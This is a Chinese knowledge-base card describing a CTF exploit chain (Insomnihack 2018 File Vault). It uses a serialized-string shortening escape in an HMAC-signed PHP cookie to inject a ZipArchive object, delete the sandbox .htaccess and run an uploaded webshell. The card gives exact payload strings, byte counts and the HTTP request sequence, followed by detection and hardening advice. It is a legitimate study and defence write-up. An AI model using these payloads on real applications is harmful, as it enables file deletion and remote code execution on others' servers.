---
id: web-php-deserialization-signed-cookie-str-replace-escape-ziparchive-htaccess-webshell
title: 签名 Cookie 文件管理器：str_replace('../','./') 变短逃逸跨对象注入 ZipArchive，借应用 open() 多态调用以 flags=9 删 .htaccess 后上传 webshell
type: scenario
domain: web
path: web/php/deserialization
technique: signed-cookie-serialize-shortening-escape-ziparchive-open-htaccess-bypass
tags:
- php
- deserialization
- serialize
- str-replace
- character-escape
- signed-cookie
- object-injection
- class-confusion
- ziparchive
- htaccess
- webshell
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1008
  verified_at: '2026-11-22T23:02:16+08:00'
  notes: 已对照原文与1张图核对：HMAC-SHA256签名cookie、myserialize前str_replace(../,./)、两对象注入String长度253/117个../共351字节、ZipArchive fakename=sha1(IP)/.htaccess+realname=9+comment=67、open动作多态调用、SQLite3/SessionHandler/XMLReader/ZipArchive四类、cat secret.php后BASE64解出flag均与原文一致（图01）。修正worker草稿中无依据的时序推断：cookie携带的ZipArchive对象仅在open动作被调用时才删文件，upload等请求不会在结束时再次删除；而应用每个index.php请求开头都会补写.htaccess，故原文『先open删、后upload』顺序按源码会被补写回来——已把原理/触发/步骤/PoC改为先upload落盘shell、最后open删除再直接访问，并在卡内注明原文未展开该时序。原文无版本信息，未设affected_versions正确。dedup最高相关web-php-deserialization-str-replace-length-shortening-escape（0.8755）、ziparchive-overwrite-file-delete（0.8546）、pop-tostring-samename-method（0.8885）及generic file-upload htaccess race（0.8967）均非同链，独立保留。未实机复现。
url: /docs/web/php/deserialization/web-php-deserialization-signed-cookie-str-replace-escape-ziparchive-htaccess-webshell/
draft: false
kb_aliases:
- Insomnihack Teaser 2018 File Vault
- str_replace ../ ./ 序列化逃逸
- HMAC 签名 cookie 对象注入
- 同名 open 方法类混淆
- ZipArchive flags 9 删 .htaccess
- 沙盒 php_flag engine off 绕过
- PHP 对象注入 代码审计
---

## 一句话结论

文件管理器把上传文件列表 `serialize()` 后放进带 HMAC-SHA256 签名的 cookie，但序列化结果在签名前被 `str_replace("../","./")` 处理——每处替换缩短 1 字节而 `s:<长度>` 声明不变。攻击者用两次正常的 changename 操作（先改第二个对象的 fakename 埋入闭合片段与完整 `ZipArchive` 序列化对象，再用 117 个 `../` 改第一个对象的 fakename 制造跨对象错位）让服务端把注入对象一起重新序列化并签名，最终 cookie 签名始终合法；反序列化后数组里多出一个 `ZipArchive` 对象，`open` 动作对其调用 `$obj->open($obj->fakename,$obj->realname)`，类混淆成 `ZipArchive::open("<sandbox>/.htaccess","9")`（CREATE|OVERWRITE）删掉禁止 PHP 执行的 `.htaccess`，配合事先落盘的 PHP 文件（或删除后不再触发补写的直接访问）即可执行拿 flag。核心教训：签名保护序列化串不等于安全，只要改变长度的处理发生在签名之前、注入经应用自身的合法操作完成，签名照样有效。

## 原理

- **应用结构与签名**：`myserialize($a)` = `str_replace("../","./", serialize($a))` 再拼接 `hash_hmac('sha256',$b,$secret)`；`myunserialize` 校验末尾 64 字节 HMAC 后才 `unserialize(去签名部分)`。签名对象是“替换之后”的字符串，且每次用户操作（upload/changename/reset）都由服务端重新序列化并签名，所以攻击者不需要也不能伪造签名——只要让服务端把恶意结构签进去即可。
- **长度前缀与实际内容脱钩**：PHP 序列化字符串是 `s:<N>:"<内容>";`，`unserialize()` 只按声明长度 `N` 读取，不校验引号位置。`../`（3 字节）替换成 `./`（2 字节）后实际内容变短、声明长度不变，解析器会按旧长度多吞掉后续字节；被多吞的字节若精心布置，就能闭合当前字符串并把后面的字节重新解释成新的数组元素/对象。
- **跨对象两步注入**（本题数组里有两个 `UploadFile`，字段 fakename/realname 均可经 changename 修改）：
  1. 先改第二个对象的 fakename，值为一段自带闭合的注入串：`";s:8:"realname";s:1:"A";}` 结束第二个对象原有结构、`i:1;O:10:"ZipArchive":7:{…}` 嵌入完整 ZipArchive 对象（fakename=目标 .htaccess 路径、realname="9"），末尾 `s:7:"comment";s:67:"` 用 67 字节长度把第二个对象原本残留的 `";s:8:"realname";s:44:"<hash>` 吞成 comment 值。该串由服务端用 `serialize()` 写入，长度 253 声明是真的，结构本身合法。
  2. 再改第一个对象的 fakename 为 117 个 `../`（351 字节）。替换后实际只剩 234 字节，解析器按 351 读取，多吞 117 字节——恰好吞到第二个对象 fakename 的 `s:253:"` 之前，使第一个对象结束后、解析器继续把第二个对象的注入串当作新的数组元素解析，最终 `$files[1]` 变成 ZipArchive 对象。
  3. **顺序不能反**：必须先改第二个（其声明长度从 7 变成 253），才能算出第一个需要溢出多少字节；互换会导致错位长度不对。
- **类混淆（同名方法多态调用）**：`open` 动作执行 `$files[$_GET['i']]->open($files[$_GET['i']]->fakename, $files[$_GET['i']]->realname)`——方法名固定是 `open`，但对象类完全由反序列化数据决定。注入 `ZipArchive` 后，这次调用即 `ZipArchive::open("<sandbox>/.htaccess", "9")`；第二个参数被 PHP 弱类型转成整数 9 = `ZipArchive::CREATE | ZipArchive::OVERWRITE`，打开即把目标当作新压缩包覆盖，未写入任何条目时对象销毁会删除该文件。原文同时列出 PHP 内置带 `open()` 的类：`SQLite3`、`SessionHandler`、`XMLReader`、`ZipArchive`，选 ZipArchive 是因为 flags=9 能删文件。
- **沙盒绕过与 .htaccess 时序**：sandbox 目录靠 `.htaccess` 的 `php_flag engine off` 禁 PHP 执行；应用在每个 index.php 请求开头都会检查 `!is_file($sandbox_dir.'/.htaccess')` 并补写，而 `open` 动作只有在 `ZipArchive::open(<sandbox>/.htaccess, 9)` 被调用并销毁对象时才会删除该文件——cookie 里只是携带 ZipArchive 对象、未被 open 的请求不会删文件。因此删除后任何再次经过 index.php 的请求（如 upload）都会把 `.htaccess` 补写回来；直接访问 sandbox 下的 `.php` 文件不经过 index.php、不会触发补写，只有当访问时 `.htaccess` 恰好已被删除且中间没有 index.php 请求，PHP 才正常执行。原文叙述顺序为『先 open 删除、后 upload shell、再直接访问』但未讨论补写时序（按源码该顺序下 upload 请求会补写防护文件）；更稳妥的顺序是先 upload 落盘 shell、最后 open 删除 `.htaccess`，随即直接访问。upload 本身不限制扩展名（扩展名取自上传文件名），上传 `.php` 内容落盘为 `sha1(content).php`。
- **为什么“签名”没起作用**：危险的不是“用户能改写签名字符串”，而是“应用把用户可控属性序列化后再做改变长度的替换，然后给结果签名”。凡是 `serialize → 变长/变短替换 → 签名/反序列化` 的顺序，替换造成的长度错位都发生在签名保护范围之内。

## 触发条件

- PHP 应用把对象数组 `serialize()` 后放 cookie 并 HMAC 签名，但序列化串在签名前经过会改变长度的字符串替换（本篇为 `str_replace("../","./")`）。
- 存在能把用户输入写入对象属性并触发重新序列化的正常功能（changename），属性值原样进入序列化串且顺序可控。
- 反序列化后按 `$obj->固定方法名($obj->属性1,$obj->属性2)` 做多态调用，使注入的原生类可被调用（方法名固定、类可控）。
- PHP 启用 zip 扩展（ZipArchive）；Web 进程对目标目录有写/删权限；上传目录在删除 `.htaccess` 后 PHP 可执行。
- 环境细节：应用在每 index.php 请求开头补写防护文件，因此 `.htaccess` 删除必须发生在直接访问落盘 `.php` 之前、且中间不再有 index.php 请求（原文未展开该时序，见原理）。

## 利用步骤

1. 信息收集：`robots.txt` 泄露 `/index.txt` 拿到源码，确认 `myserialize/myunserialize`、`str_replace("../","./")`、sandbox 与 `.htaccess` 逻辑、`open` 的多态调用。
2. 正常上传两个文件，取得含两个 `UploadFile` 的签名 cookie 序列化串，记录各字段顺序与长度。
3. 构造第二个对象的 fakename（先改）：闭合自身、注入 `ZipArchive`（fakename = `<sandbox>/.htaccess`，realname = `9`），用 `comment` 的 `s:67:` 吞掉原 realname 残留 67 字节。
4. 构造第一个对象的 fakename（后改）：重复 `../` 117 次（351 字节），使缩短 117 字节的错位正好对接第二个对象的注入串。
5. POST `action=changename&i=1` 提交第二个 fakename，再 POST `action=changename&i=0` 提交第一个 fakename（顺序不可互换）；每次提交后应用自动重签名 cookie。
6. 通过 upload 上传 `shell.php`（内容任意 PHP 代码），应用落盘为 `sandbox/<sha1(ip)>/<sha1(content)>.php`；此时请求开头的补写逻辑会让 `.htaccess` 存在，shell 还不能执行。
7. GET `index.php?action=open&i=1` 触发 `ZipArchive::open(<sandbox>/.htaccess, 9)`，对象销毁时删除 `.htaccess`；随后直接访问 `sandbox/<sha1(ip)>/<sha1(content)>.php`（不经过 index.php，不会补写 `.htaccess`）即可执行，原文随后 `cat secret.php` 并 base64 解码取得 flag。原文叙述为『先 open 删除、后 upload』，若严格照此顺序，upload 请求会重新补写 `.htaccess`，故实操应按本步骤顺序（先传 shell、最后删除）。

## PoC

长度错位的最小演示：

```php
$array = ['../../../../../../../../../../../../../', 'A";i:1;s:8:"Injected'];
$b = str_replace('../', './', serialize($array));
// 声明 s:39 的内容实际只剩 26 字节，unserialize 多吞 13 字节后把 'Injected' 解析成新的值
print_r(unserialize($b));
```

两个 fakename 的构造（原文最终 cookie 中：第一个 fakename `s:351`，第二个 fakename `s:253`，ZipArchive comment `s:67`）：

```text
# 先改 i=1 的 fakename（触发后由服务端 serialize 成 s:253，长度真实）：
";s:8:"realname";s:1:"A";}i:1;O:10:"ZipArchive":7:{s:8:"fakename";s:58:"sandbox/<sha1(IP)>/.htaccess";s:8:"realname";s:1:"9";s:6:"status";i:0;s:9:"statusSys";i:0;s:8:"numFiles";i:0;s:8:"filename";s:0:"";s:7:"comment";s:67:"

# 后改 i=0 的 fakename（117 个 ../，共 351 字节，替换后缩短 117 字节）：
../../../../../../...（重复 117 次）.../
```

```http
POST /index.php?action=changename&i=1  newname=<上面的注入串>
POST /index.php?action=changename&i=0  newname=../ × 117
POST /index.php?action=upload  file=shell.php   # 先落盘 sandbox/<sha1(IP)>/<sha1(content)>.php
GET  /index.php?action=open&i=1                 # 再删除 sandbox/<sha1(IP)>/.htaccess
GET  /sandbox/<sha1(IP)>/<sha1(content)>.php    # 直接访问，.htaccess 不存在，PHP 执行
```

## 变体与关联

- 与 `web-php-deserialization-str-replace-length-shortening-escape` 对比：同样是 `str_replace` 变短逃逸，但那张卡是无签名输入下伪造单个属性（admin123）；本卡是在 HMAC 签名 cookie 下**注入完整对象**，且注入经应用自身的重新序列化/签名流程完成，签名始终有效。
- 与 `web-php-deserialization-ziparchive-overwrite-file-delete` 对比：那张卡把 ZipArchive 定位为“方法名/参数可控的 gadget 里的文件删除 sink”；本卡是同名方法 `open()` 固定、对象类可控的类混淆调用，并给出 `flags=9`（CREATE|OVERWRITE）与删除 `.htaccess` 的沙盒绕过用法。
- 其他长度逃逸变体：`web-php-deserialization-str-replace-length-lengthening-pop-eval`（变长方向）、`web-php-deserialization-easy-serialize-php-key-name-value-escape`、`web-php-deserialization-char-escape-pop-dbctrl-sqli`。
- 变体：内置带 `open()` 的类还有 `SQLite3`、`SessionHandler`、`XMLReader`，可按版本/扩展替换 sink；`ZipArchive::open` 也可用于覆盖/删除其他敏感文件（install.lock、缓存、配置）。
- 边界：若应用改用 JSON、在反序列化前做完整性校验且签名覆盖原始用户输入、或用 `allowed_classes` 白名单（禁止 ZipArchive 等原生类），链不成立；`.htaccess` 若在每次请求（包括直接访问）前都会被补写、或目录配置 `AllowOverride None`/非 Apache，删除 `\.htaccess` 的思路失效或不需要。

## 检测与防御

- 开发：不要对序列化串做任何改变长度的替换/转义后再反序列化；路径校验应作用于使用处而不是序列化文本；cookie/会话状态改用 JSON + 签名，`unserialize` 加 `allowed_classes` 白名单，禁止 ZipArchive 等原生类。
- 对象调用：`$obj->open(...)` 前用 `instanceof` 校验类型，不要对反序列化得到的任意对象做多态方法调用。
- 沙盒/上传：禁用 PHP 执行应在上传目录/执行层配置（如容器、独立 vhost、`RemoveHandler`、只读挂载），不能只依赖可被删除的 `.htaccess`；上传扩展名白名单、落盘随机名、目录不可执行。
- 检测：cookie 中出现 `s:<N>:` 声明与实际长度不符、大量连续 `../`、`O:10:"ZipArchive"`、异常 `comment` 长度；同一会话短时间内连续 changename 后紧跟 open 且目标为 `.htaccess`；sandbox 内 `.htaccess` 消失后出现新的 `.php` 文件并被直接访问。
